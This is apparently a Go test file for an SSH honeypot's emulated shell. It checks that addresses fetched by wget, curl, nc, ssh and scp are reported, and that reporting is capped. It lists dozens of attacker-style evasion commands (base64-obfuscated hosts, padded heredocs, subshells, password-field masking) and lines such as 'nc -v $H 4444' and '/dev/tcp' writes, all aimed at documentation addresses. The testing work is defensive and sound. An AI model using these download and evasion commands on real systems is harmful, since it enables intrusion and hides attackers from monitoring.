// Copyright 2026 The f0_hpot Authors
// SPDX-License-Identifier: Apache-2.0

package sensors

import (
	"errors"
	"fmt"
	"io"
	"log"
	"math/rand"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	gossh "golang.org/x/crypto/ssh"
)

// shellRoutes are ways to have the shell act on a wget whose address an
// intruder would rather keep out of the reports (a review's 30 probes, and
// seven from the last review: a ninth target, a host past the cut of its
// target, a value masked but not carried in the password field).
// addr is the address each one fetches.
func shellRoutes() []struct{ name, user, script, addr string } {
	ff := strings.Repeat("\xff", 170)
	pad := strings.Repeat("p", 130)
	var nine []string
	for i := 0; i < 9; i++ {
		nine = append(nine, fmt.Sprintf("sudo -S id <<< Capt%dx", i))
	}
	trues := strings.Repeat("true\n", 64)
	// Eight targets that are names, so wget says nothing of connecting.
	var names []string
	for _, c := range "abcdefgh" {
		names = append(names, fmt.Sprintf("http://%c.example.com/x", c))
	}
	eight := "U='" + strings.Join(names, " ") + "'; "
	// A user name past the 256 bytes a target is shown in.
	long := "P=" + strings.Repeat("p", 300) + "; A=203.0.113; "
	// Values that fill a password field (8 of 511 bytes), delivered after
	// the session's nine captures: a tenth delivered value is left out.
	var bodies, heredocs []string
	for i, tag := range []string{"A", "B", "C"} {
		heredocs = append(heredocs, "sudo -S -k id <<"+tag)
		for j := 0; j < 3; j++ {
			bodies = append(bodies, fmt.Sprintf("%c%d%s", 'a'+i, j, strings.Repeat("q", 509)))
		}
		bodies = append(bodies, tag)
	}
	full := strings.Join(nine, "\n") + "\nA=203.0.113\n" + strings.Join(heredocs, " | ") +
		" | sudo -S -k id <<D | wget http://$A.37/x\n" + strings.Join(bodies, "\n") + "\n203.0.113.37\nD"
	return []struct{ name, user, script, addr string }{
		{"plain", "alice", "wget http://203.0.113.1/x", "203.0.113.1"},
		{"pipe ff pad", "alice", "echo " + ff + " | wget http://203.0.113.2/x", "203.0.113.2"},
		{"assign prefix ff", "alice", "X=" + ff + " wget http://203.0.113.3/x", "203.0.113.3"},
		{"env ff", "alice", "env A=" + ff + " wget http://203.0.113.4/x", "203.0.113.4"},
		{"redirect ff", "alice", ">/tmp/" + ff + " wget http://203.0.113.5/x", "203.0.113.5"},
		{"sudo -u ff root", "root", "sudo -u " + ff + " wget http://203.0.113.6/x", "203.0.113.6"},
		{"command ff", "alice", "X=" + ff + " command wget http://203.0.113.7/x", "203.0.113.7"},
		{"group ff", "alice", "{ true " + ff + "; wget http://203.0.113.8/x; }", "203.0.113.8"},
		{"subshell ff", "alice", "( true " + ff + "; wget http://203.0.113.9/x )", "203.0.113.9"},
		{"bash -c ff", "alice", "bash -c 'true " + ff + "; wget http://203.0.113.10/x'", "203.0.113.10"},
		{"bash -c pipe ff", "alice", "bash -c 'echo " + ff + " | wget http://203.0.113.11/x'", "203.0.113.11"},
		{"subst ff", "alice", "echo $(true " + ff + "; wget http://203.0.113.12/x)", "203.0.113.12"},
		{"sh heredoc pipe ff", "alice", "sh <<EOF\necho " + ff + " | wget http://203.0.113.13/x\nEOF", "203.0.113.13"},
		{"sh piped script", "alice", "printf 'true\\nwget http://203.0.113.14/x\\n' | sh", "203.0.113.14"},
		{"echo|bash script", "alice", "echo 'wget http://203.0.113.15/x' | bash", "203.0.113.15"},
		{"past 64 reports", "alice", trues + "wget http://203.0.113.16/x", "203.0.113.16"},
		{"sh heredoc 64 then", "alice", "sh <<EOF\n" + trues + "EOF\nwget http://203.0.113.17/x", "203.0.113.17"},
		{"uncaptured pw mask", "alice", strings.Join(nine, "\n") + "\necho 203.0.113.18 | sudo -S id | wget http://203.0.113.18/x", "203.0.113.18"},
		{"long pw mask", "alice", "echo " + pad + "@203.0.113.19/x | sudo -S id | wget http://" + pad + "@203.0.113.19/x", "203.0.113.19"},
		{"pw=address captured", "alice", "echo 203.0.113.20 | sudo -S id | wget http://203.0.113.20/x", "203.0.113.20"},
		{"su -c root", "root", "su -c 'wget http://203.0.113.21/x'", "203.0.113.21"},
		{"sudo bash -c", "root", "sudo bash -c 'wget http://203.0.113.22/x'", "203.0.113.22"},
		{"nohup/time/timeout", "alice", "nohup wget http://203.0.113.23/a; time wget http://203.0.113.23/b; timeout 5 wget http://203.0.113.23/c", "203.0.113.23"},
		{"subst obfuscated", "alice", "wget http://$(echo MjAzLjAuMTEzLjI0 | base64 -d)/x", "203.0.113.24"},
		{"var split", "alice", "A=203.0.113; wget http://$A.25/x", "203.0.113.25"},
		{"exec newline in quotes", "alice", "bash -c 'true\nwget http://203.0.113.26/x'", "203.0.113.26"},
		{"alias def ff", "alice", "X=" + ff + " alias q='wget http://203.0.113.27/x'\nq", "203.0.113.27"},
		{"backtick ff", "alice", "echo `true " + ff + "; wget http://203.0.113.28/x`", "203.0.113.28"},
		{"sh -c pipe in subst", "alice", "echo $(echo " + ff + " | wget http://203.0.113.29/x)", "203.0.113.29"},
		{"heredoc 64-line sh then pipe", "alice", "bash <<EOF\n" + strings.Repeat("true\n", 63) + "echo " + ff + "| wget http://203.0.113.30/x\nEOF", "203.0.113.30"},
		{"wget 9th target", "alice", eight + "wget $U http://$(echo MjAzLjAuMTEzLjMx | base64 -d)/x", "203.0.113.31"},
		{"curl 9th target", "alice", eight + "curl $U http://$(echo MjAzLjAuMTEzLjMy | base64 -d)/x", "203.0.113.32"},
		{"wget host past the cut", "alice", long + "wget http://$P@$A.33/x", "203.0.113.33"},
		{"curl host past the cut", "alice", long + "curl http://$P@$A.34/x", "203.0.113.34"},
		{"ssh host past the cut", "alice", long + "ssh $P@$A.35", "203.0.113.35"},
		{"scp host past the cut", "alice", long + "scp notes.txt $P@$A.36:/tmp", "203.0.113.36"},
		{"masked past the password field", "alice", full, "203.0.113.37"},
	}
}

// For every route, either the address the wget fetches is in some event,
// or the shell does not act on it (wget prints nothing of it).
func TestShellRoutesHideNoAddress(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	routes := shellRoutes()
	if len(routes) != 37 {
		t.Fatalf("%d routes", len(routes))
	}
	reported, notActed := 0, 0
	for _, r := range routes {
		out, errs, _, events := runSplit(testShellEnv(t, r.user), r.script, "")
		acted := strings.Contains(out+errs, r.addr) || strings.Contains(out+errs, "Connecting to")
		seen := false
		for _, e := range events {
			for _, v := range e.Detail {
				seen = seen || strings.Contains(fmt.Sprint(v), r.addr)
			}
		}
		switch {
		case seen:
			reported++
		case !acted:
			notActed++
			t.Logf("%s: not acted on", r.name)
		default:
			t.Errorf("%s: the shell acted on %s, in no event", r.name, r.addr)
		}
	}
	t.Logf("%d routes: %d reported the address, %d not acted on", len(routes), reported, notActed)
}

// At its 64th report a session ends, as a dropped connection: the
// command that would be the 65th is not run, in an exec request (here
// with a here-document's script) and at a prompt.
func TestShellSessionEndsAtItsReportCap(t *testing.T) {
	shortDelays(t, 0, 0, 0)
	env := testShellEnv(t, "alice")
	out, errs, _, events := runSplit(env, "sh <<EOF\n"+strings.Repeat("true\n", 64)+"EOF\nwget http://203.0.113.17/x", "")
	if strings.Contains(out+errs, "203.0.113.17") || !env.dropped {
		t.Errorf("exec: the wget answered %q, dropped %v", out+errs, env.dropped)
	}
	if last := events[len(events)-1]; last.Event != "session_truncated" || last.Detail["reason"] != "reports" || len(onlyCommands(events)) != shellMaxCommands {
		t.Errorf("exec: %d commands, last %s %+v", len(onlyCommands(events)), last.Event, last.Detail)
	}

	env = testShellEnv(t, "alice")
	env.PTY = true
	var term strings.Builder
	events = nil
	runShellIO(env, "", strings.NewReader(strings.Repeat("true\r", 64)+"wget http://203.0.113.17/x\rid\r"), &term, func(e shellEvent) { events = append(events, e) })
	if strings.Contains(term.String(), "Connecting") || strings.Contains(term.String(), "uid=") || !env.dropped {
		t.Errorf("at a prompt: %q, dropped %v", term.String(), env.dropped)
	}
	if n := len(onlyCommands(events)); n != shellMaxCommands {
		t.Errorf("at a prompt: %d commands reported", n)
	}

	// Over SSH: the connection ends with no exit status.
	addr, triggers := sshShellServer(t)
	client := sshLogin(t, addr)
	defer client.Close()
	session, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	got, err := session.CombinedOutput("sh <<EOF\n" + strings.Repeat("true\n", 64) + "EOF\nwget http://203.0.113.17/x")
	var missing *gossh.ExitMissingError
	if err == nil || !errors.As(err, &missing) && !errors.Is(err, io.EOF) || strings.Contains(string(got), "203.0.113.17") {
		t.Errorf("over SSH: %v, %q", err, got)
	}
	time.Sleep(50 * time.Millisecond)
	if tr := commandEvents(triggers, "session_truncated"); len(tr) != 1 || tr[0].Detail["reason"] != "reports" {
		t.Errorf("over SSH: %+v", tr)
	}
}

// Every value masked in a command travels in its event's password field,
// whole up to shellMaxPassword bytes, captured or not: after nine
// captures, the tenth password (an address) is in the command event's
// password field and nowhere else, no log line included. A password over
// 128 bytes is stored the same in its sudo_password event and its
// command's password field.
func TestShellMaskedValuesTravelInThePasswordField(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	logged := &lockedLog{}
	prev := log.Writer()
	log.SetOutput(logged)
	t.Cleanup(func() { log.SetOutput(prev) })
	addr, triggers := sshShellServer(t)
	var lines []string
	for i := 0; i < 9; i++ {
		lines = append(lines, fmt.Sprintf("sudo -S id <<< Capt%dx", i))
	}
	long := strings.Repeat("p", 130) + "@203.0.113.19/x"
	lines = append(lines, "echo 203.0.113.18 | sudo -S id | wget http://203.0.113.18/x")
	client := sshLogin(t, addr)
	session, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	_, _ = session.CombinedOutput(strings.Join(lines, "\n"))
	client.Close()
	time.Sleep(100 * time.Millisecond)
	inPassword := 0
	for _, tr := range triggers.all() {
		for k, v := range tr.Detail {
			if !strings.Contains(fmt.Sprint(v), "203.0.113.18") {
				continue
			}
			if k == "password" && tr.Detail["event"] == "command" && v == "203.0.113.18" {
				inPassword++
				if tr.Detail["masked"] != true || tr.Detail["command"] != "echo ******** | sudo -S id | wget http://********/x" ||
					fmt.Sprint(tr.Detail["targets"]) != "[http://********/x]" {
					t.Errorf("%+v", tr.Detail)
				}
				continue
			}
			t.Errorf("the address in %v.%s: %v", tr.Detail["event"], k, v)
		}
	}
	if inPassword != 1 {
		t.Errorf("the address is in %d password fields", inPassword)
	}
	if strings.Contains(logged.String(), "203.0.113.18") {
		t.Error("the address is in the log")
	}

	_, _, _, events := runSplit(testShellEnv(t, "alice"), "echo "+long+" | sudo -S id | wget http://"+long, "")
	var stored []string
	for _, e := range events {
		if e.Detail["password"] != nil {
			stored = append(stored, fmt.Sprint(e.Detail["password"]))
		}
	}
	if len(stored) != 2 || stored[0] != long || stored[1] != long {
		t.Errorf("a %d-byte password stored as %q", len(long), stored)
	}
}

// The values of a password field: whole up to shellMaxPassword bytes,
// newline between them, at most shellMaxPasswords bytes in all; the rest
// are counted in passwords_left_out and left as typed: a value is masked
// only where it is carried. The log line masks every one.
func TestShellPasswordFieldIsBounded(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	var body []string
	for i := 0; i < 12; i++ {
		body = append(body, fmt.Sprintf("echo %c%s | sudo -S -k id", 'a'+i, strings.Repeat("q", 480))) // a line's worth
	}
	_, _, _, events := runSplit(testShellEnv(t, "alice"), "bash <<EOF\n"+strings.Join(body, "\n")+"\nEOF", "")
	first := onlyCommands(events)[0]
	pw := fmt.Sprint(first.Detail["password"])
	values := strings.Split(pw, "\n")
	if len(pw) > shellMaxPasswords || len(values) != 8 || first.Detail["passwords_left_out"] != 4 || first.Detail["masked"] != true {
		t.Errorf("%d bytes, %d values, %v left out", len(pw), len(values), first.Detail["passwords_left_out"])
	}
	// Eight masked lines, then the ninth value as typed, up to the cut.
	command := fmt.Sprint(first.Detail["command"])
	if want := "bash <<EOF?" + strings.Repeat("echo ******** | sudo -S -k id?", 8) + "echo i" + strings.Repeat("q", 100); !strings.HasPrefix(command, want) {
		t.Errorf("command %q", command)
	}
	// The log masks them all.
	if strings.Contains(first.logged, strings.Repeat("q", 100)) || !strings.HasPrefix(first.logged, "bash <<EOF?echo ********") {
		t.Errorf("logged %q", first.logged)
	}
	for _, e := range onlyCommands(events)[1:] {
		if c := fmt.Sprint(e.Detail["command"]); strings.Contains(c, strings.Repeat("q", 100)) {
			t.Errorf("a password in a command it was carried by: %.40q", c)
		}
	}
}

// A network command's event carries the targets as the shell expanded
// them, at most shellMaxTargets of shellMaxTarget bytes each, and beside
// each the host and port it names; the command text stays as typed. A
// command acts on at most shellMaxTargets targets: the rest are not acted
// on, as a command past the session's reports is not.
func TestShellNetworkCommandsCarryTheirTargets(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	for _, c := range []struct{ script, text, targets, hosts string }{
		{"wget http://$(echo MjAzLjAuMTEzLjI1 | base64 -d)/x", "wget http://$(echo MjAzLjAuMTEzLjI1 | base64 -d)/x", "[http://203.0.113.25/x]", "[203.0.113.25:80]"},
		{"A=203.0.113; wget http://$A.25/x", "wget http://$A.25/x", "[http://203.0.113.25/x]", "[203.0.113.25:80]"},
		{"H=203.0.113.26; curl -s https://$H/a; nc -v $H 4444", "curl -s https://$H/a", "[https://203.0.113.26/a]", "[203.0.113.26:443]"},
		{"H=203.0.113.26; nc -v $H 4444", "nc -v $H 4444", "[203.0.113.26 4444]", "[203.0.113.26:4444]"},
		{"H=203.0.113.27; ssh root@$H", "ssh root@$H", "[root@203.0.113.27]", "[203.0.113.27:22]"},
		{"H=203.0.113.27; ssh -p 2222 root@$H", "ssh -p 2222 root@$H", "[root@203.0.113.27]", "[203.0.113.27:2222]"},
		{"H=203.0.113.28; scp notes.txt root@$H:/tmp", "scp notes.txt root@$H:/tmp", "[root@203.0.113.28:/tmp]", "[203.0.113.28:22]"},
		{"H=203.0.113.29; echo x > /dev/tcp/$H/80", "echo x > /dev/tcp/$H/80", "[/dev/tcp/203.0.113.29/80]", "[203.0.113.29:80]"},
		{"H=203.0.113.30; nc $H 4444", "nc $H 4444", "[203.0.113.30 4444]", "[203.0.113.30:4444]"},
		{"curl -s http://[2001:db8::1]:8080/x", "curl -s http://[2001:db8::1]:8080/x", "[http://[2001:db8::1]:8080/x]", "[[2001:db8::1]:8080]"},
	} {
		_, _, _, events := runSplit(testShellEnv(t, "alice"), c.script, "")
		found := false
		for _, e := range onlyCommands(events) {
			if e.Detail["command"] == c.text {
				found = true
				if got := fmt.Sprint(e.Detail["targets"]); got != c.targets {
					t.Errorf("%s: targets %s, want %s", c.script, got, c.targets)
				}
				if got := fmt.Sprint(e.Detail["target_hosts"]); got != c.hosts {
					t.Errorf("%s: target_hosts %s, want %s", c.script, got, c.hosts)
				}
			}
		}
		if !found {
			t.Errorf("%s: no command %q in %q", c.script, c.text, commandTexts(events))
		}
	}
	// At most eight, each cut, its host whole; the ninth is not fetched.
	long := "http://" + strings.Repeat("u", 200) + "@203.0.113.31/" + strings.Repeat("a", 60)
	_, errs, _, events := runSplit(testShellEnv(t, "alice"), "wget "+long+" http://203.0.113.32/1 http://203.0.113.32/2 http://203.0.113.32/3 http://203.0.113.32/4 http://203.0.113.32/5 http://203.0.113.32/6 http://203.0.113.32/7 http://203.0.113.32/8 http://203.0.113.32/9", "")
	targets, _ := onlyCommands(events)[0].Detail["targets"].([]string)
	hosts, _ := onlyCommands(events)[0].Detail["target_hosts"].([]string)
	if len(targets) != shellMaxTargets || len(targets[0]) != shellMaxTarget || targets[7] != "http://203.0.113.32/7" {
		t.Errorf("targets %d: %q", len(targets), targets)
	}
	if len(hosts) != shellMaxTargets || hosts[0] != "203.0.113.31:80" || hosts[7] != "203.0.113.32:80" {
		t.Errorf("target_hosts %q", hosts)
	}
	if strings.Contains(errs, "/8") || strings.Contains(errs, "/9") || !strings.Contains(errs, "/7") {
		t.Errorf("past eight targets wget fetched: %q", errs)
	}
	// One target named twice is one target.
	_, _, _, events = runSplit(testShellEnv(t, "alice"), "curl http://203.0.113.33/ http://203.0.113.33/", "")
	if got := fmt.Sprint(onlyCommands(events)[0].Detail["targets"]); got != "[http://203.0.113.33/]" {
		t.Errorf("a target twice: %s", got)
	}
}

// A target is held at shellMaxTarget plus shellMaxPassword bytes until
// its line is reported (masking sees a whole password before the cut),
// and its host apart.
func TestShellTargetIsHeldBounded(t *testing.T) {
	s := &shellSession{env: testShellEnv(t, "alice")}
	huge := "http://" + strings.Repeat("u", 64<<10) + "@203.0.113.38/x"
	if !s.target(huge, "203.0.113.38", "80") {
		t.Fatal("the first target was not kept")
	}
	held := s.targets[s.seq]
	if len(held) != 1 || len(held[0].raw) != shellMaxTarget+shellMaxPassword || held[0].host != "203.0.113.38:80" {
		t.Errorf("held %d bytes, host %q", len(held[0].raw), held[0].host)
	}
	s.target("x", strings.Repeat("h", 64<<10), strings.Repeat("9", 64<<10))
	if h := s.targets[s.seq][1].host; len(h) > shellMaxTarget {
		t.Errorf("a host held at %d bytes", len(h))
	}
}

// A command a child shell runs from a script is charged to the session's
// work, as a line is.
func TestShellScriptCommandsAreChargedToTheWork(t *testing.T) {
	for _, c := range []struct {
		script string
		lines  int
	}{
		{"printf 'true\\ntrue\\ntrue\\n' | cat", 1},
		{"printf 'true\\ntrue\\ntrue\\n' | sh", 1 + 3},
		{"sh <<EOF\ntrue\ntrue\nEOF", 1 + 2 + 2}, // the line, the body's lines, the commands
	} {
		env := testShellEnv(t, "alice")
		runSplit(env, c.script, "")
		if env.workLines != c.lines {
			t.Errorf("%q: %d lines charged, want %d", c.script, env.workLines, c.lines)
		}
	}
}

// Cleaning shows each byte that is not UTF-8 as one '?', and never makes
// text longer.
func TestReportTextIsNeverLonger(t *testing.T) {
	if got := reportText("a\xffb\xfe\xe2\x82c\u0085d\u200be", 100); got != "a?b???c?d?e" {
		t.Errorf("%q", got)
	}
	r := rand.New(rand.NewSource(5))
	for i := 0; i < 20000; i++ {
		b := make([]byte, r.Intn(40))
		r.Read(b)
		s := string(b)
		for _, n := range []int{len(s), 7, 1000} {
			got := reportText(s, n)
			if len(got) > len(s) || len(got) > n || !utf8.ValidString(got) {
				t.Fatalf("%q, %d: %q", s, n, got)
			}
		}
	}
}

// A sensor holds at most sshMaxSensorSessions session channels open, its
// connections together; one more is refused as a server out of them
// refuses it (resource shortage), reported once a connection; one closed
// makes room.
func TestSSHSessionsAreCappedPerSensor(t *testing.T) {
	addr, triggers := sshTestServer(t, sshConfig{})
	var clients []*gossh.Client
	var open []*gossh.Session
	for len(open) < sshMaxSensorSessions {
		c := sshLogin(t, addr)
		defer c.Close()
		clients = append(clients, c)
		for i := 0; i < sshMaxSessions-2 && len(open) < sshMaxSensorSessions; i++ {
			s, err := c.NewSession()
			if err != nil {
				t.Fatalf("session %d: %v", len(open)+1, err)
			}
			open = append(open, s)
		}
	}
	last := clients[len(clients)-1]
	for i := 0; i < 3; i++ {
		_, err := last.NewSession()
		var refused *gossh.OpenChannelError
		if !errors.As(err, &refused) || refused.Reason != gossh.ResourceShortage || refused.Message != "open failed" {
			t.Fatalf("session %d: %v, want resource shortage, open failed", sshMaxSensorSessions+1, err)
		}
	}
	time.Sleep(50 * time.Millisecond)
	if got := refusals(triggers); len(got) != 1 || got[0].Detail["kind"] != "session" {
		t.Fatalf("want one session refusal reported, got %+v", got)
	}
	_ = open[0].Close()
	deadline := time.Now().Add(3 * time.Second)
	for {
		s, err := last.NewSession()
		if err == nil {
			_ = s.Close()
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("no room after a session closed: %v", err)
		}
		time.Sleep(20 * time.Millisecond)
	}
}

// Tab completes a name with a space as bash does (a backslash before it),
// and the command reads the file: cat Q3<Tab> reports the file and the
// token it belongs to. ls on the terminal quotes such a name as GNU ls
// does; piped, it does not.
func TestShellQuotedNames(t *testing.T) {
	env := testShellEnv(t, "alice")
	env.FS = ParseDecoyFiles(map[string]interface{}{"agent_id": "agent-1", "files": []interface{}{
		map[string]interface{}{"name": "Q3 budget.xlsx", "data": "AQID", "artifact_of": "abc23456"},
		map[string]interface{}{"name": "notes.txt", "text": "x\n"},
		map[string]interface{}{"name": "it's.txt", "text": "x\n"},
	}})
	env.PTY = true
	var out strings.Builder
	var cmds, reads []shellEvent
	runShellIO(env, "", strings.NewReader("cat Q3\t\rls\rls | cat\rls -l\rexit\r"), &out, func(e shellEvent) {
		switch e.Event {
		case "command":
			cmds = append(cmds, e)
		case "file_read":
			reads = append(reads, e)
		}
	})
	if len(cmds) < 4 {
		t.Fatalf("%d commands\n%s", len(cmds), out.String())
	}
	if c := cmds[0].Detail; c["command"] != `cat Q3\ budget.xlsx` {
		t.Errorf("cat Q3<Tab>: %+v", c)
	}
	if len(reads) != 1 || reads[0].Detail["file"] != "Q3 budget.xlsx" || reads[0].Detail["artifact_of"] != "abc23456" {
		t.Errorf("cat Q3<Tab> read %+v", reads)
	}
	lines := strings.Split(strings.ReplaceAll(out.String(), "\r\n", "\n"), "\n")
	find := func(cmd string) []string {
		for i, l := range lines {
			if strings.HasSuffix(l, "$ "+cmd) {
				var got []string
				for _, o := range lines[i+1:] {
					if strings.Contains(o, "$ ") {
						break
					}
					got = append(got, o)
				}
				return got
			}
		}
		return nil
	}
	// GNU ls: a name that needs quoting in single quotes (double when it
	// holds one), and the others a space in, so the names line up.
	if got := find("ls"); fmt.Sprintf("%q", got) != fmt.Sprintf("%q", []string{`"it's.txt"   notes.txt  'Q3 budget.xlsx'`}) {
		t.Errorf("ls on the terminal: %q", got)
	}
	// Piped: a name a line, as typed.
	if got := find("ls | cat"); fmt.Sprintf("%q", got) != fmt.Sprintf("%q", []string{"it's.txt", "notes.txt", "Q3 budget.xlsx"}) {
		t.Errorf("ls piped: %q", got)
	}
	if got := find("ls -l"); len(got) != 4 || !strings.HasSuffix(got[1], ` "it's.txt"`) || !strings.HasSuffix(got[2], "2024  notes.txt") || !strings.HasSuffix(got[3], ` 'Q3 budget.xlsx'`) {
		t.Errorf("ls -l on the terminal: %q", got)
	}
}

// /etc/resolv.conf is systemd-resolved's stub file, as on a stock Ubuntu
// 24.04 server, and ls lists it.
func TestShellResolvConf(t *testing.T) {
	out, status, _ := execShell(testShellEnv(t, "alice"), "cat /etc/resolv.conf; ls /etc")
	if status != 0 || !strings.Contains(out, "# This is /run/systemd/resolve/stub-resolv.conf managed by man:systemd-resolved(8).\n") ||
		!strings.Contains(out, "\nnameserver 127.0.0.53\noptions edns0 trust-ad\nsearch .\n") || !strings.Contains(out, "\nresolv.conf\n") {
		t.Errorf("status %d: %q", status, out)
	}
}

// ssh -V answers the client of the persona's OpenSSH package, to
// standard error, as the default banner names it; nothing is connected.
func TestShellSSHVersion(t *testing.T) {
	for _, script := range []string{"ssh -V", "ssh -V root@203.0.113.40"} {
		out, errs, status, events := runSplit(testShellEnv(t, "alice"), script, "")
		if status != 0 || out != "" || errs != "OpenSSH_9.6p1 Ubuntu-3ubuntu13.5, OpenSSL 3.0.13 30 Jan 2024\n" {
			t.Errorf("%s: status %d, %q, %q", script, status, out, errs)
		}
		if _, ok := onlyCommands(events)[0].Detail["targets"]; ok {
			t.Errorf("%s: a target", script)
		}
	}
}

// A file read is a report: one that would pass the session's cap ends the
// session before the file is shown, as a command past it is not run.
func TestShellFileReadPastTheCapShowsNothing(t *testing.T) {
	for _, cmd := range []string{"cat notes.txt", "head -n 1 notes.txt", "grep secret notes.txt"} {
		env := testShellEnv(t, "alice")
		env.reportCap = 2 // whoami, then the command: its file_read is the third
		out, _, events := execShell(env, "whoami; "+cmd)
		if strings.Contains(out, "secret") {
			t.Errorf("%s: the file was shown past the cap: %q", cmd, out)
		}
		var names []string
		for _, e := range events {
			names = append(names, e.Event)
		}
		if want := []string{"command", "command", "session_truncated"}; !slices.Equal(names, want) {
			t.Errorf("%s: events %v, want %v", cmd, names, want)
		}
	}
}

// A file a redirect reads (cmd < file) is read as cat reads it: reported
// once as file_read, and not shown when that report would pass the cap.
func TestShellRedirectReadIsReported(t *testing.T) {
	env := testShellEnv(t, "alice")
	out, _, events := execShell(env, "base64 < report.docx; wc -c < notes.txt; cat < notes.txt")
	var reads []string
	for _, e := range events {
		if e.Event == "file_read" {
			reads = append(reads, fmt.Sprintf("%v@%v:%v", e.Detail["file"], e.Detail["seq"], e.Detail["artifact_of"]))
		}
	}
	if want := []string{"report.docx@1:abc23456", "notes.txt@2:<nil>"}; !slices.Equal(reads, want) {
		t.Errorf("reads %v, want %v (output %q)", reads, want, out)
	}
	env = testShellEnv(t, "alice")
	env.reportCap = 2
	out, _, events = execShell(env, "whoami; cat < notes.txt")
	if strings.Contains(out, "secret") || len(events) != 3 || events[2].Event != "session_truncated" {
		t.Errorf("past the cap: output %q, events %+v", out, events)
	}
}
